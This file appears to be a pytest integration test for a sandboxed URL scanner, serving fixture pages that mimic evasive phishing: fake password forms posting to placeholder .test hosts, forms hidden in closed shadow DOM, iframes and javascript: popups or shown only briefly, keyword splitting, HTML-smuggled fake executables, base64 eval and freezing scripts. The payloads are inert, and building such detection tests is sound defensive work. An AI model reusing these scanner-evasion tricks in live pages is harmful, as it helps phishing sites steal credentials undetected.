# SPDX-FileCopyrightText: 2026 GuatX
# SPDX-License-Identifier: AGPL-3.0-or-later
"""Ce que la capture VOIT d'une page qui se comporte mal, contre l'image runner
réelle : redirection tardive, téléchargements, HTML smuggling, iframe, popup,
shadow DOM, script externe, appels réseau différés.

Chaque page de la fixture reproduit un comportement qui sortait « benign », sans
trace, avant `runner_recon/observe.py`. Même pattern que les autres tests
d'intégration : docker requis (skip sinon), réseau privé dédié, nettoyage en
`finally`. Le garde egress est coupé ici (cible privée) ; il a ses propres tests
(tests/test_egress_integration.py)."""
from __future__ import annotations

import hashlib
import json
import shutil
import subprocess
import time
import uuid
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path

import pytest

pytestmark = pytest.mark.integration

_ROOT = Path(__file__).resolve().parent.parent
_IMAGE = "ocular-runner-recon:latest"
_PAYLOAD = b"MZ" + b"A" * 5000          # signature PE, contenu inerte

_SITE = r'''
import http.server
import time
PAYLOAD = b"MZ" + b"A" * 5000
FORM = b'<form action="http://%s.test/p" method="post"><input type="password" name="p"></form>'
PASSING = b"""<!doctype html><title>Passage</title><p>Une page ordinaire, avec assez de mots.</p><div id="h"></div><script>
const lieu = %s;
setTimeout(() => { lieu.innerHTML = "<p>verify your acc" + "ount</p><fo"
  + "rm action='http://passe.test/p'><input type='pass" + "word'>"
  + "<input name=localName><input name=outerHTML><input name=parentNode><input name=getAttribute></form>"
  + "<img name=querySelectorAll id=nodeType>"; }, 3000);
setTimeout(() => { lieu.innerHTML = ""; }, 6000);</script>"""
BRIEF = b"""<!doctype html><title>Bref</title><p>Une page ordinaire, avec assez de mots.</p><div id="h"></div><script>
setTimeout(() => { %s.innerHTML = "<p>verify your acc" + "ount</p><fo"
  + "rm action='http://bref.test/p'><input type='pass" + "word'></form>";
  setTimeout(() => { %s; }, 400); }, 3300);</script>"""
ALERT = b"""<!doctype html><title>Alerte</title><p>Une page ordinaire, avec assez de mots.</p>
<form action="/entrer"><input type="password"></form><p id="t">Bienvenue parmi nous</p><script>
const t = document.getElementById("t");
setTimeout(() => { t.innerHTML = "Votre comp" + "te sera <b>suspen" + "du</b> ce soir"; }, 2500);
setTimeout(() => { t.textContent = "Bienvenue parmi nous"; }, 4500);</script>"""
# Une popup ouverte sur une adresse `javascript:` : le navigateur ne l'annonce a personne.
POPUP = b"""<!doctype html><title>Popup</title><p>Une page ordinaire, avec assez de mots.</p><script>
const W = window.W = "<p>verify your acc" + "ount</p><fo" + "rm action='http://js.test/p'><input type='pass" + "word'></form>";
setTimeout(() => { %s }, 1000);</script>"""
BASED = b"""<!doctype html><title>Base</title><p>Une page ordinaire, avec assez de mots.</p><div id="h"></div><script>
const AWAY = "http://ailleurs.test:9000/", b = document.createElement("base");
const F = (to) => "<fo" + "rm method=post act" + "ion='" + to + "'><input type='pass" + "word'></form>";
%s</script>"""
PAGES = {
    "/js-popup": POPUP % b"window.open('javascript:opener.W')",
    "/js-popup-cadre": POPUP % b"""window.open("javascript:'<iframe id=f></iframe><script>setTimeout(() => { f.srcdoc = opener.W; }, 500)</scr" + "ipt>'")""",
    # Remplie plus tard, sans adresse, et detachee de la page.
    "/js-popup-ecrite": POPUP % b"""const p = window.open("javascript:void(0)");
setTimeout(() => { p.opener = null; p.document.write(W); p.document.close(); }, 900)""",
    "/js-popup-ailleurs": POPUP % b"""window.open("javascript:'<iframe src=http://ailleurs.test:9000/cadre></iframe>'")""",
    "/js-popup-dessous": POPUP % b"""window.open("javascript:'<p>patientez</p><script>const W = opener.W; setTimeout(() => { document.body.innerHTML = W; }, 3000)</scr" + "ipt>'");
setTimeout(() => { location.href = "http://ailleurs.test:9000/calme"; }, 1500)""",
    "/js-popup-texte": POPUP % b"""window.W = "<p>Votre compte est suspen" + "du</p>"; window.open("javascript:opener.W")""",
    # Le texte qui presse, tout au bout d'une longue popup.
    "/js-popup-longue": POPUP % b"""window.W = "<form action=/x><input type='pass" + "word'></form><p>" + "mot ".repeat(20000)
  + "</p><p>Votre compte est suspen" + "du</p>"; window.open("javascript:opener.W")""",
    # Ouverte par l'iframe d'un autre site, qui s'en va ; puis coupee de tout avant d'etre remplie.
    "/js-popup-tiers": b"""<!doctype html><title>Tiers</title><p>Une page ordinaire, avec assez de mots.</p>
<iframe id="f" src="http://ailleurs.test:9000/ouvre"></iframe><script>setTimeout(() => { document.getElementById("f").remove(); }, 2000)</script>""",
    "/ouvre": POPUP % b"""window.open("javascript:'<p>patientez</p><script>const W = opener.W; setTimeout(() => { document.body.innerHTML = W; }, 2500)</scr" + "ipt>'")""",
    "/js-popup-coupee": b"""<!doctype html><title>Tiers</title><p>Une page ordinaire, avec assez de mots.</p>
<iframe src="http://ailleurs.test:9000/ouvre-coupee"></iframe>""",
    "/ouvre-coupee": POPUP % b"""const p = window.open("javascript:'<p>patientez</p><iframe srcdoc=bonjour-tout-le-monde></iframe>'");
setTimeout(() => { p.W = W; p.opener = null; p.location.href = "javascript:W"; }, 1200);
setTimeout(() => { window.open("javascript:'<p>une autre popup</p>'"); }, 1800)""",
    "/js-popup-vide": POPUP % b"window.open('javascript:void(0)')",
    "/hop": b"""<!doctype html><title>Leurre</title><script src="/ext.js"></script>
<iframe src="/cadre"></iframe><div id="h"></div><script>
document.getElementById("h").attachShadow({mode: "open"}).innerHTML =
  "<form action=" + "'http://ombre" + ".test/p' method='post'><input type='password'></form>";
const lien = (href, nom) => { const a = document.createElement("a");
  a.href = href; a.download = nom; document.body.append(a); a.click(); };
lien("/dl/facture.zip", "facture.zip");
lien(URL.createObjectURL(new Blob([new Uint8Array([77, 90, 1, 2, 3])])), "contrebande.exe");
window.open("/popup");
</script>""",
    "/cadre": b"<!doctype html><p>Votre compte est suspendu</p>" + FORM % b"cadre",
    "/popup": b"<!doctype html><title>popup</title>" + FORM % b"popup",
    "/ext.js": b'eval(atob("dmFyIGE9MQ=="));',
    "/tardive": b"""<!doctype html><title>Patientez</title>
<script>setTimeout(() => { location.href = "/connexion"; }, 6000)</script>""",
    "/refresh": b"""<!doctype html><title>Patientez</title>
<meta http-equiv="refresh" content="11;url=/connexion">""",
    "/connexion": b"<!doctype html><title>Connexion</title>" + FORM % b"tardif",
    "/minuteur": b"""<!doctype html><title>Minuteur</title>
<script>for (const t of [500, 2500, 5000]) setTimeout(() => fetch("/t" + t), t)</script>""",
    "/calme": b"<!doctype html><title>Calme</title><p>rien</p>",
    "/efface": b"<!doctype html><title>Efface</title><p>verify your account</p>" + FORM % b"efface" + b"""<script>
setTimeout(() => { document.body.innerHTML = "<p>Une page ordinaire, avec assez de mots.</p>"; }, 5000)</script>""",
    "/etape": b"<!doctype html><title>Etape</title><p>verify your account</p>" + FORM % b"etape" + b"""<script>
setTimeout(() => { location.href = "/arrivee"; }, 5000)</script>""",
    "/arrivee": b"<!doctype html><title>Arrivee</title><p>Une page ordinaire, avec assez de mots.</p>",
    # Part, mais le serveur d'arrivée tarde : le formulaire reste affiché en attendant.
    "/attente": b"<!doctype html><title>Attente</title><p>verify your account</p>" + FORM % b"attente" + b"""<script>
location.href = "/lente";</script>""",
    "/lente": b"<!doctype html><title>Lente</title><p>Une page ordinaire, avec assez de mots.</p>",
    # Part vers une réponse vide : la page reste, et efface son formulaire juste avant.
    "/impasse": b"<!doctype html><title>Impasse</title><p>verify your account</p>" + FORM % b"impasse" + b"""<script>
location.href = "/vide"; setTimeout(() => { document.documentElement.innerHTML =
  "<body><p>Une page ordinaire, avec assez de mots.</p>"; }, 5000);</script>""",
    # Un script lent à venir retient la fin du chargement, puis efface tout.
    "/retenue": b"<!doctype html><title>Retenue</title><p>verify your account</p>" + FORM % b"retenue"
        + b"<script src=/lent.js></script>",
    "/lent.js": b"document.documentElement.innerHTML = '<body><p>Une page ordinaire, avec assez de mots.</p>';",
    # Change d'adresse sans changer de document, et ment sur l'âge de celui-ci.
    "/adresse": b"""<!doctype html><title>Adresse</title><p>Une page ordinaire, avec assez de mots.</p><script>
eval(atob("MQ=="));
Object.defineProperty(window, "performance", {get: () => ({timeOrigin: Math.random(), now: () => 0})});
setTimeout(() => { history.pushState({}, "", "/autre"); document.documentElement.innerHTML =
  "<body><p>Une page ordinaire</p><fo" + "rm action='http://adresse.test/p'><input name='carte'></form>"; }, 5000)</script>""",
    # Se fige plus longtemps que l'écran initial (30 s) et la première lecture (5 s) n'attendent.
    "/fige": b"""<!doctype html><title>Fige</title><p>Une page ordinaire, avec assez de mots.</p><script>
setTimeout(() => { const t = Date.now(); while (Date.now() - t < 40000); }, 50)</script>""",
    # La même, dès l'ouverture : c'est le chargement qui attend.
    "/fige-ouverture": b"""<!doctype html><title>Fige</title><p>Une page ordinaire, avec assez de mots.</p><script>
const t = Date.now(); while (Date.now() - t < 40000);</script>""",
    # Coupé en deux : entier, le formulaire serait lu dans le script lui-même.
    "/ombre": b"""<!doctype html><title>Ombre</title><p>Une page ordinaire, avec assez de mots.</p><div id="h"></div><script>
document.getElementById("h").attachShadow({mode: "closed"}).innerHTML = "<p>verify your acc" + "ount</p><fo"
  + "rm action='http://ferme.test/p'><input type='pass" + "word'></form>";</script>""",
    # Un formulaire entre deux lectures : montré à 3 s, retiré à 6 s, l'observation en dure 8.
    "/passe-page": PASSING % b"document.getElementById('h')",
    "/passe-ombre": PASSING % b"document.getElementById('h').attachShadow({mode: 'closed'})",
    "/passe-cadre": b"""<!doctype html><title>Cadre</title><p>Une page ordinaire, avec assez de mots.</p>
<iframe src="/passe-page"></iframe>""",
    # D'un autre site : hors d'atteinte si Chromium lui donnait un processus à part.
    "/passe-ailleurs": b"""<!doctype html><title>Ailleurs</title><p>Une page ordinaire, avec assez de mots.</p>
<iframe sandbox="allow-scripts allow-forms" src="http://ailleurs.test:9000/passe-page"></iframe>""",
    # Montrés moins longtemps qu'il ne s'écoule entre deux lectures, puis emportés par le départ de l'iframe.
    "/bref": BRIEF % (b"document.getElementById('h')", b"location.href = '/calme'"),
    "/bref-ombre": BRIEF % (b"document.getElementById('h').attachShadow({mode: 'closed'})", b"location.href = '/calme'"),
    # Un shadow root posé sur un élément déjà là ne se signale pas.
    "/bref-vide": BRIEF % (b"(window.r = document.getElementById('h').attachShadow({mode: 'closed'}))", b"r.innerHTML = ''"),
    "/bref-cadre": b"""<!doctype html><title>Cadre</title><p>Une page ordinaire, avec assez de mots.</p>
<iframe src="/bref"></iframe>""",
    "/bref-cadre-ombre": b"""<!doctype html><title>Cadre</title><p>Une page ordinaire, avec assez de mots.</p>
<iframe src="/bref-ombre"></iframe>""",
    # Le formulaire reste, le texte qui presse passe.
    "/alerte": ALERT, "/alerte-cadre": b"""<!doctype html><title>Cadre</title><p>Une page ordinaire, avec assez de mots.</p>
<iframe src="/alerte"></iframe>""",
    # Une vraie connexion, a l'adresse complete du site.
    # Le `<base>` de la page vaut aussi pour l'iframe qu'elle ecrit ; retire, il a deja servi.
    "/base-cadre": BASED % b"""b.href = AWAY; document.head.append(b);
document.body.append(document.createElement("iframe")); frames[0].document.body.innerHTML = F("/p");""",
    "/base-bref": BASED % b"""document.getElementById("h").innerHTML = F("/p");
setTimeout(() => { b.href = AWAY; document.head.append(b); setTimeout(() => { b.remove(); }, 400); }, 2500);""",
    # Affiche, mais absent du HTML : une balise vide s'y ecrit sans ce qu'un script y a range.
    "/base-dedans": BASED % b"""b.style.display = "block"; document.body.append(b); b.innerHTML = F(AWAY + "p");""",
    # Un champ montre en meme temps fait garder toute la page, ou le formulaire n'est pas ecrit.
    "/base-leurre": BASED % b"""b.style.display = "block"; b.innerHTML = F(AWAY + "p");
const d = document.createElement("div"); d.append(document.createElement("input"), b); document.body.append(d);""",
    "/base-leurre-ombre": BASED % b"""b.style.display = "block"; b.innerHTML = F(AWAY + "p");
document.getElementById("h").attachShadow({mode: "closed"}).append(document.createElement("input"), b);""",
    # L'iframe change d'adresse entre son `<base>` et son formulaire.
    "/base-adresse": b"""<!doctype html><title>Base</title><p>Une page ordinaire, avec assez de mots.</p>
<iframe src="/base-mobile"></iframe>""",
    "/base-mobile": BASED % b"""b.href = AWAY; document.head.append(b);
setTimeout(() => { b.remove(); history.pushState({}, "", "/autre"); document.getElementById("h").innerHTML = F("/p"); }, 1500);""",
    "/chez-soi": b"""<!doctype html><title>Connexion</title><p>Une page ordinaire, avec assez de mots.</p>
<form id="f" method="post"><input type="password"></form><script>f.action = location.origin + "/p";</script>""",
    # Un piege, qui finit sur le site ou il envoie la saisie.
    "/chez-le-collecteur": b"""<!doctype html><title>Piege</title><p>Une page ordinaire, avec assez de mots.</p>
<form action="http://ailleurs.test:9000/p" method="post"><input type="password"></form>
<script>setTimeout(() => { location.href = "http://ailleurs.test:9000/calme"; }, 3000)</script>""",
    # Montré pendant un départ, une fois la page déjà lue.
    "/passe-depart": PASSING % b"document.getElementById('h')"
        + b"<script>setTimeout(() => { location.href = '/lente'; }, 2500)</script>",
    "/en-morceaux": b"<!doctype html><title>x</title><p>Une page ordinaire, avec assez de mots.</p>"
        + b"".join(b"<script defer src=/m%d.js></script>" % i for i in range(700)),
}

class H(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        path = self.path.split("?")[0]
        if path == "/depart":
            self.send_response(302)
            self.send_header("Location", "/hop")
            self.end_headers()
            return
        if path in ("/lente", "/lent.js"):
            time.sleep(8)
        if path == "/vide":
            time.sleep(6)
            self.send_response(204)
            self.end_headers()
            return
        self.send_response(200)
        if path.startswith("/dl/"):
            self.send_header("Content-Type", "application/octet-stream")
            self.send_header("Content-Disposition", "attachment; filename=" + path[4:])
            body = PAYLOAD
        else:
            body = PAGES.get(path, b"ok")
            self.send_header("Content-Type", "text/javascript" if path.endswith(".js") else "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, *a):
        pass

http.server.ThreadingHTTPServer(("0.0.0.0", 9000), H).serve_forever()
'''

_PATHS = ("/depart", "/tardive", "/refresh", "/minuteur", "/calme", "/dl/mise-a-jour.exe", "/efface", "/etape", "/ombre", "/adresse", "/fige", "/fige-ouverture", "/attente", "/retenue", "/impasse",
          "/passe-page", "/passe-ombre", "/passe-cadre", "/passe-depart", "/passe-ailleurs",
          "/bref-vide", "/bref-cadre", "/bref-cadre-ombre", "/alerte", "/alerte-cadre",
          "/js-popup", "/js-popup-cadre", "/js-popup-ecrite", "/js-popup-ailleurs", "/js-popup-dessous",
          "/js-popup-texte", "/js-popup-vide", "/js-popup-longue", "/js-popup-tiers", "/js-popup-coupee",
          "/chez-soi", "/chez-le-collecteur", "/base-cadre", "/base-bref", "/base-dedans",
          "/base-leurre", "/base-leurre-ombre", "/base-adresse", "/en-morceaux")


@pytest.fixture(scope="module")
def captures() -> dict[str, dict]:
    """Une capture par page, deux à la fois (un navigateur ≈ 1 Gio)."""
    docker = shutil.which("docker")
    if docker is None:
        pytest.skip("docker CLI absent de l'hôte")
    subprocess.run([docker, "build", "-f", "runner_recon/Dockerfile", "-t", _IMAGE, "."],
                   cwd=_ROOT, check=True, capture_output=True, timeout=900)
    suffix = uuid.uuid4().hex[:8]
    net, site = f"ocular-exhaustive-net-{suffix}", f"ocular-exhaustive-site-{suffix}"
    subprocess.run([docker, "network", "create", net], check=True, capture_output=True)
    try:
        subprocess.run([docker, "run", "-d", "--rm", "--name", site, "--network", net, "--network-alias", "ailleurs.test",
                        "python:3.11-slim", "python3", "-c", _SITE], check=True, capture_output=True)
        probe = "import urllib.request; urllib.request.urlopen('http://localhost:9000/calme', timeout=1)"
        for _ in range(30):
            if subprocess.run([docker, "exec", site, "python3", "-c", probe],
                              capture_output=True).returncode == 0:
                break
            time.sleep(0.5)

        def capture(path: str) -> dict:
            from sandbox.containers import RECON_SECCOMP, base_hardening
            proc = subprocess.run(
                [docker, "run", *base_hardening(f"ocular-exhaustive-{uuid.uuid4().hex[:8]}"),
                 "--network", net, "--security-opt", f"seccomp={RECON_SECCOMP}",
                 "--tmpfs", "/work:size=512m,mode=1777", "--tmpfs", "/tmp:size=64m,mode=1777",
                 "--memory", "4g", "--pids-limit", "512", "-e", "OCULAR_EGRESS_GUARD=0",
                 _IMAGE, "--url", f"http://{site}:9000{path}"],
                cwd=_ROOT, capture_output=True, timeout=120)
            assert proc.stdout, proc.stderr.decode()[-2000:]
            return json.loads(proc.stdout)["result"]

        with ThreadPoolExecutor(max_workers=2) as pool:
            yield dict(zip(_PATHS, pool.map(capture, _PATHS)))
    finally:
        subprocess.run([docker, "rm", "-f", site], capture_output=True)
        subprocess.run([docker, "network", "rm", net], capture_output=True)


def _path(url: str) -> str:
    return "/" + url.split(":9000/", 1)[-1]


def _signals(result: dict) -> set[str]:
    return {s["key"] for s in result["triage"]["signals"]}


@pytest.mark.parametrize("page", ["/tardive", "/refresh"])
def test_late_redirect_is_followed(captures, page):
    r = captures[page]
    assert _path(r["dom"]["final_url"]) == "/connexion"
    assert [_path(u) for u in r["dom"]["redirect_chain"]] == [page, "/connexion"]
    assert "http://tardif.test/p" in [f["action"] for f in r["dom"]["forms"]]
    assert "final" in [s["phase"] for s in r["screenshots"]]   # le faux login est MONTRÉ


def test_a_form_is_external_only_when_it_leaves_the_site_that_shows_it(captures):
    at_home, trap = captures["/chez-soi"], captures["/chez-le-collecteur"]
    assert at_home["verdict"] == "benign" and any(f["action"].endswith(":9000/p") for f in at_home["dom"]["forms"])
    assert trap["verdict"] == "suspicious" and trap["dom"]["final_url"] == "http://ailleurs.test:9000/calme"


@pytest.mark.parametrize("path", [p for p in _PATHS if p.startswith("/base-")])
def test_a_base_moves_every_form_of_its_page(captures, path):
    assert captures[path]["verdict"] == "suspicious"


def test_delayed_requests_are_seen(captures):
    seen = {_path(n["url"]) for n in captures["/minuteur"]["network"]}
    assert {"/t500", "/t2500", "/t5000"} <= seen


def test_page_downloads_are_identified_never_stored(captures):
    r = captures["/depart"]
    by_name = {d["filename"]: d for d in r["downloads"]}
    archive, smuggled = by_name["facture.zip"], by_name["contrebande.exe"]
    assert archive["sha256"] == "sha256:" + hashlib.sha256(_PAYLOAD).hexdigest()
    assert archive["size"] == len(_PAYLOAD)
    assert archive["kind"] == "pe" and archive["executable"]   # un .zip qui n'en est pas un
    assert smuggled["smuggled"] and smuggled["executable"] and smuggled["size"] == 5
    assert all(d["trigger"] == "page" and d["error"] is None for d in r["downloads"])
    # `malicious` vient de l'iframe (mot de passe + urgence + envoi externe).
    assert r["verdict"] == "malicious"
    assert {"html_smuggling", "executable_download", "auto_download"} <= _signals(r)


def test_download_is_not_a_redirect(captures):
    chain = [_path(u) for u in captures["/depart"]["dom"]["redirect_chain"]]
    assert chain == ["/depart", "/hop"]


def test_forms_outside_the_main_document_are_found(captures):
    forms = {f["action"]: f for f in captures["/depart"]["dom"]["forms"]}
    assert _path(forms["http://cadre.test/p"]["source"]) == "/cadre"
    assert _path(forms["http://popup.test/p"]["source"]) == "/popup"
    assert forms["http://ombre.test/p"]["source"] == "shadow-dom"
    assert all(f["method"] == "POST" for f in forms.values())
    assert [_path(u) for u in captures["/depart"]["dom"]["popups"]] == ["/popup"]


def test_external_script_content_is_read(captures):
    script = next(s for s in captures["/depart"]["scripts"] if s["url"].endswith("/ext.js"))
    assert script["sha256"] and script["size"] == len('eval(atob("dmFyIGE9MQ=="));')
    assert {"Dynamic code evaluation", "Base64 decode"} <= set(script["rules"])


def test_a_page_cut_into_hundreds_of_scripts_is_read_in_full(captures):
    """Des sites modernes en chargent plus de 600 : ce n'est pas une raison de les laisser « unknown »."""
    r = captures["/en-morceaux"]
    assert len({s["url"] for s in r["scripts"] if s["sha256"]}) == 700 and r["verdict"] == "benign"


def test_submitted_url_that_is_a_file(captures):
    r = captures["/dl/mise-a-jour.exe"]
    (d,) = r["downloads"]
    assert d["trigger"] == "navigation" and d["executable"] and d["size"] == len(_PAYLOAD)
    assert r["dom"]["redirect_chain"] == []
    assert not [c for c in r["console"] if c["level"] == "error"]   # ce n'est pas un échec
    assert r["triage"]["band"] == "medium" and r["verdict"] == "unknown"   # aucune page à juger


def test_quiet_page_stays_benign(captures):
    r = captures["/calme"]
    assert r["verdict"] == "benign" and r["triage"]["score"] == 5
    assert r["downloads"] == [] and r["dom"]["popups"] == [] and r["scripts"] == []
    assert len(r["screenshots"]) == 1


@pytest.mark.parametrize("path,action,source", [
    ("/efface", "http://efface.test/p", "initial"),
    ("/etape", "http://etape.test/p", "/etape"),
    ("/attente", "http://attente.test/p", "/attente"),
    ("/retenue", "http://retenue.test/p", "/retenue"),
    ("/impasse", "http://impasse.test/p", "initial|/impasse"),     # selon la lecture arrivée la première
    ("/ombre", "http://ferme.test/p", "shadow-dom"),
    ("/passe-page", "http://passe.test/p", "initial"),
    ("/passe-ombre", "http://passe.test/p", "shadow-dom"),
    ("/passe-cadre", "http://passe.test/p", "/passe-page"),
    ("/passe-ailleurs", "http://passe.test/p", "/passe-page"),
    ("/bref-vide", "http://bref.test/p", "shadow-dom"),
    ("/bref-cadre", "http://bref.test/p", "/bref"),
    ("/bref-cadre-ombre", "http://bref.test/p", "/bref-ombre"),
    ("/js-popup", "http://js.test/p", "about:blank"),
    ("/js-popup-cadre", "http://js.test/p", "about:srcdoc"),
    ("/js-popup-ailleurs", "http://cadre.test/p", "/cadre"),
    ("/js-popup-dessous", "http://js.test/p", "about:blank"),
    ("/js-popup-tiers", "http://js.test/p", "about:blank"),
    ("/js-popup-ecrite", "http://js.test/p", "/js-popup-ecrite|about:blank"),
])
def test_a_trap_shown_only_for_a_while_or_out_of_reach_counts(captures, path, action, source):
    r = captures[path]
    assert r["verdict"] == "malicious"
    (form,) = r["dom"]["forms"]
    assert form["action"] == action and form["source"].split(":9000")[-1] in source.split("|")


def test_a_new_address_is_not_a_new_document(captures):
    # Un code obscurci, puis un formulaire : une seule page, donc deux indices qui se recoupent.
    assert captures["/adresse"]["verdict"] == "malicious"


def test_a_popup_nobody_hears_any_more_is_not_cleared(captures):
    """Le navigateur ne l'a jamais annoncée, et rien ne la relie plus aux autres fenêtres. Ni son iframe,
    qui parle encore en partant, ni une autre popup, ouverte ensuite, ne répondent à sa place."""
    assert captures["/js-popup-coupee"]["verdict"] == "unknown"


def test_a_popup_never_announced_still_tells_its_text(captures):
    assert "Account suspended text" in {f["rule"] for f in captures["/js-popup-texte"]["static_findings"]}
    assert captures["/js-popup-longue"]["verdict"] == "suspicious"
    assert captures["/js-popup-vide"]["verdict"] == "benign"


@pytest.mark.parametrize("path", ["/fige", "/fige-ouverture"])
def test_a_page_that_blocks_its_first_reading_is_not_cleared(captures, path):
    assert captures[path]["verdict"] == "unknown"


@pytest.mark.parametrize("path", ["/alerte", "/alerte-cadre"])
def test_a_text_that_hurries_counts_even_once_gone(captures, path):
    """Seul, un champ de mot de passe n'accuse personne."""
    r = captures[path]
    assert "Account suspended text" in {f["rule"] for f in r["static_findings"]} and r["verdict"] == "suspicious"
